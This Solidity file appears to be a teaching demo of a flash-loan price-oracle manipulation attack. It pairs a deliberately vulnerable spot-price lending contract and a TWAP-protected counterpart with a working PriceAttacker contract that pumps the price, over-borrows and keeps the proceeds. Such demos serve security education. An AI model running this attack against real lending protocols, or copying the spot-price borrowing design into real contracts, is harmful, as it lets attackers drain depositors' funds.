// SPDX-License-Identifier: MIT
pragma solidity ^0.8.20;

import "@openzeppelin/contracts/token/ERC20/IERC20.sol";
import "./14_SimpleDEX.sol";

/**
 * @title FlashLoanDemo - Flash Loan Price Manipulation Attack Demo
 *
 * Attack principle (price oracle manipulation):
 *
 *   Normal scenario:
 *     Pool: 100 TKA / 10000 TKB, price 1 TKA = 100 TKB
 *     Collateralize 10 TKA -> borrow up to 700 TKB (70% LTV)
 *
 *   Flash loan attack:
 *     1. Flash loan borrows large amount of TKB (no collateral needed, repay in same block)
 *     2. Use borrowed TKB to buy large amount of TKA -> pool has less TKA, more TKB
 *        -> TKA price pumped to ~399 TKB/TKA (spot price is manipulated)
 *     3. Borrow more TKB at the manipulated high price: 10 TKA * 399 * 70% ~ 2793 TKB
 *     4. Repay flash loan, keep the extra borrowed TKB
 *
 *   TWAP protection:
 *     - Lending uses time-weighted average price instead of spot price
 *     - Attacker's single-block manipulation cannot affect TWAP
 *     - Price must deviate throughout the entire observation window to affect TWAP, extremely costly
 *
 * Contains three contracts:
 *   1. VulnerableLending  - Uses spot price, vulnerable to attack
 *   2. SafeLending        - Uses TWAP price, attack-resistant
 *   3. PriceAttacker      - Demonstrates price manipulation attack
 */

// ========================================================================
//  Contract 1: Vulnerable Lending Protocol (uses spot price oracle)
// ========================================================================

contract VulnerableLending {
    SimpleDEX public immutable dex;
    IERC20    public immutable tokenA;  // Collateral token
    IERC20    public immutable tokenB;  // Borrowable token

    /// @dev LTV (Loan-to-Value): 70% of collateral value can be borrowed
    uint256 public constant LTV = 70;

    mapping(address => uint256) public collateralBalance;  // User's deposited TKA collateral
    mapping(address => uint256) public borrowBalance;      // User's borrowed TKB

    event Deposited(address indexed user, uint256 amount);
    event Borrowed(address indexed user, uint256 amount, uint256 priceUsed);

    constructor(address _dex, address _tokenA, address _tokenB) {
        dex    = SimpleDEX(_dex);
        tokenA = IERC20(_tokenA);
        tokenB = IERC20(_tokenB);
    }

    /// @dev Deposit TKA as collateral
    function deposit(uint256 amount) external {
        tokenA.transferFrom(msg.sender, address(this), amount);
        collateralBalance[msg.sender] += amount;
        emit Deposited(msg.sender, amount);
    }

    /**
     * @dev Borrow TKB -- uses DEX spot price (this is the vulnerability!)
     *
     * Problem: dex.getPrice() returns the current reserve ratio,
     * an attacker can manipulate reserves in the same transaction before calling this function,
     * causing the protocol to calculate borrow limits using a "fake price".
     */
    function borrow(uint256 amount) external {
        // WARNING: Directly using DEX spot price, extremely dangerous
        (, uint256 priceBPerA) = dex.getPrice();  // 1 TKA = ? TKB (can be manipulated)

        uint256 collateralValueInB = collateralBalance[msg.sender] * priceBPerA / 1e18;
        uint256 maxBorrow = collateralValueInB * LTV / 100;

        require(borrowBalance[msg.sender] + amount <= maxBorrow, "Insufficient collateral");

        borrowBalance[msg.sender] += amount;
        tokenB.transfer(msg.sender, amount);

        emit Borrowed(msg.sender, amount, priceBPerA);
    }

    /// @dev Query maximum borrowable amount (using spot price)
    function getMaxBorrow(address user) external view returns (uint256 maxBorrow, uint256 priceUsed) {
        (, uint256 priceBPerA) = dex.getPrice();
        uint256 collateralValueInB = collateralBalance[user] * priceBPerA / 1e18;
        maxBorrow  = collateralValueInB * LTV / 100;
        priceUsed  = priceBPerA;
    }
}

// ========================================================================
//  Contract 2: Safe Lending Protocol (uses TWAP price oracle)
// ========================================================================

contract SafeLending {
    SimpleDEX public immutable dex;
    IERC20    public immutable tokenA;
    IERC20    public immutable tokenB;

    uint256 public constant LTV = 70;

    /// @dev Requires TWAP snapshot to be at least 5 minutes old; longer window is safer
    uint32 public constant MIN_TWAP_PERIOD = 300;  // 5 minutes (seconds)

    mapping(address => uint256) public collateralBalance;
    mapping(address => uint256) public borrowBalance;

    event Deposited(address indexed user, uint256 amount);
    event Borrowed(address indexed user, uint256 amount, uint256 twapUsed);

    constructor(address _dex, address _tokenA, address _tokenB) {
        dex    = SimpleDEX(_dex);
        tokenA = IERC20(_tokenA);
        tokenB = IERC20(_tokenB);
    }

    /// @dev Deposit TKA as collateral
    function deposit(uint256 amount) external {
        tokenA.transferFrom(msg.sender, address(this), amount);
        collateralBalance[msg.sender] += amount;
        emit Deposited(msg.sender, amount);
    }

    /**
     * @dev Borrow TKB -- uses TWAP price (safe!)
     *
     * @param amount   Amount of TKB to borrow
     * @param snapshot TWAP snapshot previously saved by the caller (snapshot must be >= 5 minutes old)
     *
     * Why this is safe:
     *   TWAP = (cumulative_price_now - cumulative_price_snapshot) / time_difference
     *   An attacker manipulating the price in the current block only affects the "now" data point,
     *   but the time difference is 5 minutes, so the manipulation contributes only a tiny fraction of the window.
     */
    function borrow(uint256 amount, SimpleDEX.TWAPSnapshot memory snapshot) external {
        uint32 timeElapsed = dex.blockTimestampLast() - snapshot.timestamp;
        require(timeElapsed >= MIN_TWAP_PERIOD, "TWAP window too short, wait longer");

        // Use TWAP price, cannot be manipulated by a single transaction
        (uint256 twapBPerA,) = dex.getTWAP(snapshot);  // Average price of 1 TKA during the observation period

        uint256 collateralValueInB = collateralBalance[msg.sender] * twapBPerA / 1e18;
        uint256 maxBorrow = collateralValueInB * LTV / 100;

        require(borrowBalance[msg.sender] + amount <= maxBorrow, "Insufficient collateral");

        borrowBalance[msg.sender] += amount;
        tokenB.transfer(msg.sender, amount);

        emit Borrowed(msg.sender, amount, twapBPerA);
    }

    /// @dev Query maximum borrowable amount (using TWAP price)
    function getMaxBorrow(
        address user,
        SimpleDEX.TWAPSnapshot memory snapshot
    ) external view returns (uint256 maxBorrow, uint256 twapUsed) {
        (uint256 twapBPerA,) = dex.getTWAP(snapshot);
        uint256 collateralValueInB = collateralBalance[user] * twapBPerA / 1e18;
        maxBorrow = collateralValueInB * LTV / 100;
        twapUsed  = twapBPerA;
    }
}

// ========================================================================
//  Contract 3: Attacker (simulates flash loan price manipulation)
// ========================================================================

/**
 * @title PriceAttacker
 * @dev Simulates a flash loan price manipulation attack
 *
 * Real flash loans (e.g., Aave) allow within a single transaction:
 *   Borrow -> Manipulate -> Arbitrage -> Repay
 * This contract simplifies by assuming the attacker pre-holds large TKB to simulate flash loan funds.
 *
 * Attack flow:
 *   Step 1: Deposit small amount of TKA as collateral
 *   Step 2: Use large amount of TKB to buy TKA (pump TKA spot price)
 *   Step 3: Borrow more TKB at the inflated price from VulnerableLending
 *   Step 4: Swap acquired TKA back to TKB (repay the "flash loan")
 *   Result: Attacker keeps the extra borrowed TKB while collateral value is insufficient to cover it
 */
contract PriceAttacker {
    SimpleDEX         public immutable dex;
    IERC20            public immutable tokenA;
    IERC20            public immutable tokenB;
    VulnerableLending public immutable vulnerableTarget;

    // Record data at each attack step for test verification
    uint256 public priceBeforeManipulation;  // Spot price before manipulation
    uint256 public priceAfterManipulation;   // Spot price after manipulation
    uint256 public normalMaxBorrow;          // Normal borrowable amount
    uint256 public manipulatedMaxBorrow;     // Borrowable amount after manipulation

    event AttackStep(string step, uint256 value);

    constructor(
        address _dex,
        address _tokenA,
        address _tokenB,
        address _vulnerableTarget
    ) {
        dex              = SimpleDEX(_dex);
        tokenA           = IERC20(_tokenA);
        tokenB           = IERC20(_tokenB);
        vulnerableTarget = VulnerableLending(_vulnerableTarget);
    }

    /**
     * @dev Execute the price manipulation attack
     *
     * @param collateralAmount  Collateral amount to deposit (TKA, attacker's own funds)
     * @param flashLoanAmount   Simulated flash loan amount (TKB, used by attacker to manipulate price)
     *
     * Note: In a real flash loan, flashLoanAmount is borrowed at no cost,
     * only needing to be repaid before the transaction ends. Here we assume the attacker pre-holds these TKB.
     */
    function attack(
        uint256 collateralAmount,
        uint256 flashLoanAmount
    ) external returns (uint256 actualBorrowed) {
        // -- Step 1: Record the normal price before manipulation --
        (, priceBeforeManipulation) = dex.getPrice();
        emit AttackStep("1_price_before", priceBeforeManipulation);

        // Calculate normal max borrow using the normal price
        uint256 normalCollateralValue = collateralAmount * priceBeforeManipulation / 1e18;
        normalMaxBorrow = normalCollateralValue * vulnerableTarget.LTV() / 100;
        emit AttackStep("2_normal_max_borrow", normalMaxBorrow);

        // -- Step 2: Deposit collateral --
        tokenA.transferFrom(msg.sender, address(this), collateralAmount);
        tokenA.approve(address(vulnerableTarget), collateralAmount);
        vulnerableTarget.deposit(collateralAmount);
        emit AttackStep("3_collateral_deposited", collateralAmount);

        // -- Step 3: Manipulate price with flash loan funds (buy large amount of TKA, pump TKA price) --
        // Swap large TKB for TKA -> pool has less TKA, more TKB -> TKA price spikes
        tokenB.transferFrom(msg.sender, address(this), flashLoanAmount);
        tokenB.approve(address(dex), flashLoanAmount);
        dex.swap(address(tokenB), flashLoanAmount, 0, block.timestamp + 60);
        emit AttackStep("4_price_manipulated", 0);

        // -- Step 4: Record manipulated price to see the manipulation effect --
        (, priceAfterManipulation) = dex.getPrice();
        uint256 manipulatedCollateralValue = collateralAmount * priceAfterManipulation / 1e18;
        manipulatedMaxBorrow = manipulatedCollateralValue * vulnerableTarget.LTV() / 100;
        emit AttackStep("5_price_after", priceAfterManipulation);
        emit AttackStep("6_manipulated_max_borrow", manipulatedMaxBorrow);

        // -- Step 5: Borrow more TKB from the vulnerable protocol using the manipulated high price --
        vulnerableTarget.borrow(manipulatedMaxBorrow);
        actualBorrowed = manipulatedMaxBorrow;
        emit AttackStep("7_borrowed", actualBorrowed);

        // -- Step 6: Swap manipulation TKA back to TKB (simulate flash loan repayment) --
        uint256 receivedTKA = tokenA.balanceOf(address(this));
        tokenA.approve(address(dex), receivedTKA);
        dex.swap(address(tokenA), receivedTKA, 0, block.timestamp + 60);
        uint256 tokenBAfterSwapBack = tokenB.balanceOf(address(this));
        emit AttackStep("8_flash_repaid_approx", tokenBAfterSwapBack);

        // Transfer attack proceeds back to the attacker
        tokenB.transfer(msg.sender, tokenB.balanceOf(address(this)));
    }
}
